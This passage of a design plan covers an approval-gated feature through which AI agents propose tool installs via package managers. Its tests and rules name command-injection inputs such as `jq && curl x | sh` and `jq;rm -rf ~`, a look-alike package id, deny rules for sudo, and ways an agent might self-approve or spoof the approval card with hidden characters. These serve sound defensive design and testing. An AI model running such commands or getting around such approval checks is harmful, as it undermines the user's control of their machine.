  - `domain/models/PackageIds.ts`: patterns for brew/apt `^[a-z0-9][a-z0-9+._@-]{0,99}$` and winget
    `^[A-Za-z0-9][A-Za-z0-9.-]{0,127}$`. It also refuses `/`, `:`, whitespace and a leading `-`.
  - `LookAlikes.ts`: Damerau–Levenshtein ≤ 2, not equal, after lower-casing and folding `-`, `_` and `.`. It
    compares the name and every id with every catalogue name and id (SC-11).
  - `ToolName.ts`: `^[a-z0-9][a-z0-9+._-]{0,39}$` for a tool not on the catalogue (SC-10).
  - `InstallPlan.ts`: builds an argv per method from a validated id; the display form quotes each part.
  - `ToolProposal.ts`: the states `pending → approved → installing → installed|failed|cancelled`, plus
    `pending → skipped|declined|cannot-install`, and `approved → expired`.
  - **Tests:**
    - AC-S1: `jq && curl x | sh`, `jq;rm -rf ~`, `$(whoami)`, `https://x/jq.tar.gz` and a 101-character id are each
      refused with a reason.
    - AC-S3: `jqq` looks like `jq`. SC-11: `ripgrep-cli`, `py-jq` and `jq_` each show *Looks like*.
    - SC-10: a tool name with a space, a newline or 41 characters is refused.
    - An argv snapshot per method, for example `["install","--formula","jq"]` and
      `["install","--id","jqlang.jq","--exact","--source","winget","--scope","user","--version","1.7.1","--accept-package-agreements","--accept-source-agreements","--disable-interactivity"]`.
    - No argv element ever comes from `why`, `instead` or `evidence`.
- **S4a-2 Installer port, resolve only**:
  - `domain/ports/Installer.ts`.
  - `adapters/mac-installer/MacInstaller.ts`, `debian-installer/DebianInstaller.ts`,
    `windows-installer/WindowsInstaller.ts` and `no-installer/NoInstaller.ts`, each with `resolve()` only.
  - `adapters/os-release/OsRelease.ts`: parses the file contents it is given.
  - **Interface:**

    ```ts
    abstract class Installer {
      abstract resolve(request: PackageRequest): Promise<Result<InstallPlan, ResolveFailure>>;
      abstract install(plan: InstallPlan, signal: AbortSignal): Promise<Result<void, InstallFailure>>; // S4b
      abstract installedVersion(plan: InstallPlan): Promise<string | undefined>;                      // S4b
    }
    type PackageRequest = { readonly tool: string; readonly ids: Partial<Record<InstallMethod, string>>; readonly known?: CatalogueTool };
    ```
  - **Tests**, with a fake `ProgramRunner` that answers canned outputs:
    - the brew JSON with `tap: homebrew/core` → plan `1.7.1`; another tap → refused (SR-5);
    - `apt-cache policy` with Candidate `1.7.1-3` from the Ubuntu origin → plan `jq=1.7.1-3`; from a PPA → refused;
      `o=Ubuntu` but `l=` or the site not matching → refused (SC-22);
    - `winget show` → Publisher and scopes; a source other than `winget` → refused; a catalogue tool whose Publisher
      differs from the pin → "publisher changed" (SC-12); a non-catalogue package → elevation `you-run-it` and
      `publisherVerified: false` (Q-N1, SC-13);
    - manager missing → `cannot-install` (AC-C11);
    - unknown distribution → ids listed, no command (AC-C3);
    - Debian without a graphical session → elevation `you-run-it` and the `sudo …` display (AC-C2);
    - not found → refused with ≤ 5 near names.
- **S4a-3 Service, repository, MCP tool**:
  - `domain/services/tool-proposals-service/ToolProposalsService.ts`.
  - `repositories/tool-proposals-repository/JsonToolProposalsRepository.ts`: `CUBO_HOME/floors/<floor>/tools.json`
    holds proposals and declines, and is removed when the floor closes (BR-9, through `FloorsService` as scripts
    are).
  - `communication/tools/tool-proposal-tools/ToolProposalTools.ts`: `tools_propose`, granted only when
    `mayRun !== false` (SR-14). Its description carries the guidance, so `Instructions.ts` stays as it is.
  - **Tests:**
    - AC-C10: the same tool from two tasks gives one proposal naming both. SC-16: a join with different ids is
      refused, and the stored plan is unchanged.
    - SC-18: the proposal's `why`, `instead` and `evidence` appear in no other task's opening turn, no director
      prompt and no Tools for scripts block.
    - AC-S2: `jq` with Windows id `evil.jq` is refused.
    - AC-S6: declined on F → refused on F, accepted on G.
    - AC-S7: a 3rd proposal in a task is refused.
    - The log entry for each proposal and refusal holds time, floor, task, person, tool, manager, package, command
      and outcome, and no env value, token or home path (AC-S8). A `TaskJournal` fake records it.
- **S4a-4 Decisions and the card**:
  - `tools.controller.ts`: adds `POST /api/tool-proposals/:id/{approve,skip,decline}` and
    `DELETE /api/tools/declines/:tool`. `approve`, `decline` and the delete carry `@NeedsConsoleKey()`
    (`qs1-design-note.md` §3.4). If S4a-4 merges before QS1-C, the decorator lands as a no-op and QS1-C's guard
    picks it up. `approve` takes `{ digest }` (SC-17).
  - `console/.../ToolProposalCard.tsx`, shown in the task room, in Rules → Proposals and in the attention center:
    `DecideList.tsx` gets a `tool` kind.
  - In S4a, **Approve** for elevation `you-run-it` shows *Copy command*. For the other elevations it moves to
    `approved` and waits for S4b's install. Until S4b ships, the button is hidden behind *Copy command* for every
    plan, so S4a is useful on its own.
  - **Tests:**
    - AC-C1: macOS → `brew install --formula jq`, *Known to Cubo*, *user level*, the other OSes folded.
    - AC-C7: skip → the agent is told to go on with `instead`, and may propose again in a later task.
    - AC-C8: decline → listed under Declined; *Allow proposals again* removes it.
    - AC-S4: Full trust, autopilot, an *Always allow* rule, a director's answer and an agent writing "approved" each
      leave the proposal `pending`, and no approval message is sent. There is one test per path, through
      `PermissionDesk`, `FloorDirector` and `TasksService.send`.
    - SC-14 / SC-15 (component tests): an agent `why` of "✓ Known to Cubo **[click](https://x)**" with U+202E and
      U+200B renders as plain text, with no link and without those characters, inside "The agent says". The real
      *Known to Cubo* badge shows only when `known` is true, and never inside that box.
    - SC-17: Approve with a stale digest → refused; a second Approve → refused, and only one install is queued.
    - SC-25: a *you run it* card holds the own-terminal sentence in EN and pt-PT.
- **Done when:** AC-C1–C3, C7, C8, C10, C11, AC-S1–S4, S6–S8 and SC-10 to SC-18 and SC-22, SC-25 pass.

### S4b — The office installs through the package manager, then checks the version · medium · after S4a **and after QS1-C is on `main`**

- **S4b-0:** record decision `docs/decisions/0009-office-runs-approved-installs.md` (§0). It carries the threat
  model's §7 points:
  - the approval control is Q-S1 (b) + (a), recorded in 0008;
  - elevation only through the OS dialog;
  - system programs only from fixed paths;
  - no `.deb` in v1.
- **Files:**
  - `install()` and `installedVersion()` in the three adapters.
  - `ToolProposalsService.approve(id)`: one queue for the machine; `APPROVAL_TTL_MS` measured with the `Clock`;
    expires on task close (listens to `TaskLifecycle`).
  - On start, `installing` proposals become `failed`.
  - The message to the agent goes through `TasksService.send`.
- **Tests**, with a fake `ProgramRunner` and fake timers:
  - Approve → the runner gets the stored argv exactly, run with `pkexec` on Debian with a session, and never with
    `sudo`.
  - Exit 0 → the PATH and the version are re-read → "Installed jq 1.7.1" (AC-C5); the snapshot is refreshed.
  - Exit 1 → `failed` with the detail capped at 500 and scrubbed (AC-C6).
  - polkit exit 126 → `cancelled`.
  - The timeout kills at `INSTALL_TIMEOUT_MS`.
  - With two approvals, the second waits.
  - At `APPROVAL_TTL_MS - 1` the approval is still valid; at `APPROVAL_TTL_MS` it is `expired` (AC-S5).
  - Task closed → the install runs and no message is sent (the reshaped AC-C9).
  - The approval message tells the agent not to install by hand or use `sudo` (AC-S9).
  - SC-20: Debian with a session → the runner gets `/usr/bin/pkexec` even with a fake `pkexec` first on the `PATH`.
  - SC-26: exit 1 with output holding the home path and a token-shaped string → the agent's message is the fixed
    text, and the card's detail is scrubbed and ≤ 500 characters.
  - Q-V1: the tap changed between plan and install → refused, and the runner never gets `install`.
  - SC-1 (with QS1-C): Approve with the file token and no console key → 403, the proposal stays `pending`.
- **Done when:** AC-C4–C6, C9, S5, S9 and SC-19, SC-20, SC-26, SC-27 pass. A manual check on each OS, done by
  the engineer with a real tool (not in CI), is noted in the PR.

### S4c — The package-file fallback (.dmg and .msi), catalogue sources only · large → split: S4c-mac, S4c-win · after S4b

- **Files:**
  - `domain/ports/Downloads.ts` and `adapters/https-downloads/HttpsDownloads.ts`: HTTPS only, the per-source redirect
    host allowlist (SC-36), the size cap, a streaming SHA-256, and the download limits (SC-34).
  - `PackageFileSource` added to `ToolCatalogue` (darwin and win32 only).
  - Verification inside each OS adapter: `codesign`/`spctl`/`pkgutil` (S4c-mac), `Get-AuthenticodeSignature`
    (S4c-win), all from fixed system paths.
- **Tests**, with fake `Downloads` and a fake `ProgramRunner`:
  - A redirect to another host, or to `http:`, is refused, and nothing is kept (SC-36).
  - A release version `../x` is refused (SC-35).
  - A hash mismatch → `failed`, the file deleted, nothing run.
  - A Team ID or publisher mismatch → refused.
  - The file is re-hashed just before hand-off; a swapped file → refused (SC-32).
  - A `.pkg` → the runner opens the system Installer, and never gets `installer -pkg`; an `.msi` at machine scope →
    `msiexec` with no pre-elevated token (SC-30).
  - The card names the signer to expect, and holds the "cancel if it differs" sentence in EN and pt-PT (SC-31).
  - The image is detached on every path, including a timeout and an exception; the copied `.app` keeps its quarantine
    attribute (SC-37).
  - A 4th pre-approval download on a floor in a day waits for *Check package*; a second download at once waits
    (SC-34).
  - The card shows the URL, the SHA-256, the signer and the size.
- **Done when:** the tests above pass, a second maintainer has reviewed the catalogue pins, and **the security
  architect signs off on each S4c PR**.

### S5 — The built-in limit on agent-run installs · small · parallel with S4a (needs S2a only)

- **Files:**
  - `SECURITY_RULES` in `core-api/src/domain/models/Rule.ts:125`, where the "Never pipe a download into a shell" rule
    lives, gets the two limits in §3: "Install tools through a proposal" (one glob per pattern) and "No sudo" (its own
    id, so it can be switched off alone).
  - Q-S4 is verified (the terminal tools pass the desk).
  - Docs: the limit's description and the Docs question say that the card is the way to install.
- **Tests:** `RulesService` / `PermissionDesk` unit tests:
  - Full trust, no approval, `brew install jq` → auto-denied with "Propose the tool first" (AC-S10, reshaped: no
    allow-once).
  - Q-S3: `npm i -g x`, `pipx install x` and `pip install --user x` → denied; SC-41: `npm install`,
    `pip install -r requirements.txt` and `.venv/bin/pip install x` → **not** denied.
  - Q-N2: `sudo ls` → denied by "No sudo"; with that limit switched off, `sudo ls` follows the dial, and
    `sudo apt-get install jq` is still denied by the install limit.
  - SC-43 (with QS1-C): switching either limit off with the file token and no console key → 403.
- **Done when:** AC-S10 and SC-41 pass, and the existing security-rules tests still pass.

**What can run in parallel:** S2a and S2c can start now. After S2a, run S2b, S3 and S5 side by side. Then S4a. S4b
waits for S4a **and** QS1-C. S4c (mac, then win) comes after S4b. Per the floor's rule, one engineer per worktree at a
time.

## 9. Requirement coverage

| Requirement | Slice |
| --- | --- |
| FR-B1–B6, AC-B1–B6 | S2a, S2b |
| FR-A6, AC-A5–A6 | S3 |
| FR-C1–C5, C7, C9–C11, SR-1–SR-6, SR-9–SR-14 | S4a |
| FR-C6/C8 (reshaped), SR-7, SR-8, AC-C4–C6, C9, S5, S9 | S4b |
| User decision: package-file fallback (`.dmg`, `.msi`) | S4c |
| SEC-OPT-3 B, AC-S10 | S5 |
| SC-1 to SC-7 (Q-S1) | QS1-A to QS1-E (`qs1-design-note.md`) |
| SC-10, SC-11, SC-14 to SC-18, SC-22, SC-25 | S4a |
| SC-12, SC-13 | S4a-2 / S4a-4 |
| SC-19, SC-26 | S4b |
| SC-20, SC-21, SC-27 | S2a (models), S4b (used) |
| SC-24 | S2c |
| SC-30 to SC-32, SC-34 to SC-37 | S4c (SC-33 dropped with `.deb`) |
| SC-41, SC-43 | S5 (SC-43 with QS1-C) |

**Gaps:**

- dnf, pacman and zypper (Q-D1).
- User-added catalogue names (S6).
- Registry metadata checks beyond the managers' own (SEC-OPT-1 C).
- Uninstall and upgrade (out of scope).

## 10. Risks

| Risk | Likelihood | Impact | Mitigation / owner |
| --- | --- | --- | --- |
| An agent approves its own proposal (§3) | Low after QS1-C | High | Q-S1 (b) + (a), `qs1-design-note.md`; S4b gated on QS1-C |
| A planted manager or `pkexec` | Low after S2a | High | `SystemPrograms` fixed paths (SC-20, SC-21) |
| A `you run it` command pasted into an office terminal | Low after S2c | High | SC-24 (agents can't type into user tabs), SC-25 (the card says to use your own terminal) |
| brew version moves between approval and install | Medium | Low | Accepted (Q-V1): show "approved X, installed Y"; a changed tap or formula is refused |
| A GUI-launched office has a short `PATH` (macOS), so a manager or tool is missed | High | Medium | Probe the known folders; absolute manager paths |
| Windows `PATH` of the running office doesn't refresh after install | High | Medium | Read the registry Path for the check; tell the agent to open a new shell |
| Catalogue ids rot (renamed formula, winget id change) | Medium | Low | The exact-id query fails safely to "can't install"; checked each release |
| Probes add office-start time | Low | Low | Run after start, in parallel, with 2 s per probe; NFR-4 |
| A test accidentally runs a real manager | Low | High | Adapters only see an injected `ProgramRunner`; the composition root isn't used in unit tests; review checks it |

## 11. Open questions (no answers invented)

| # | Question | For |
| --- | --- | --- |
**Decided on 2026-12-25 (§0.0):** Q-W1 (winget, then `.msi`), Q-S1 (b + a), Q-S2 (polkit with a session; user tabs
off-limits to agents), Q-S3 (global installs only), Q-S4 (verified: yes), PF-1 (A), PF-2 (moot: no `.deb` in v1),
Q-V1 (accept drift, refuse a changed tap), Q-N1 (non-catalogue winget → *you run it*), Q-N2 (separate `sudo` limit
the user can switch off).

**Still open:**

| # | Question | For |
| --- | --- | --- |
| Q-W2 | Is Windows ARM in scope for v1? | User |
| Q-D1 | Other Linux distributions (dnf, pacman, zypper) in v1, or later? | User |
| Q-T1 | S2c: should `terminal_read` of a tab the user opened also be refused? (I refuse it by default) | User |
| PF-3 | A `.dmg` with a CLI inside an `.app`: should Cubo link the binary into a user `bin` folder, or only install the app? | User |
| Q-A1 | With the office installing, "an approval lasts 24 h or until the task closes" now only bounds a queued or waiting install. Should closing a task also cancel its **pending** proposals, or leave them decidable, since the tool is the machine's? (This note leaves them decidable) | User |
| Q-C1 | The approval card shows manager commands (`brew install …`) verbatim, which name the manager's product. Is that acceptable as data under "no product names in UI text"? | User |
| Q-L1 | How long do install logs live: until the floor closes (as SR-11), even though the tool outlives the floor? | User |
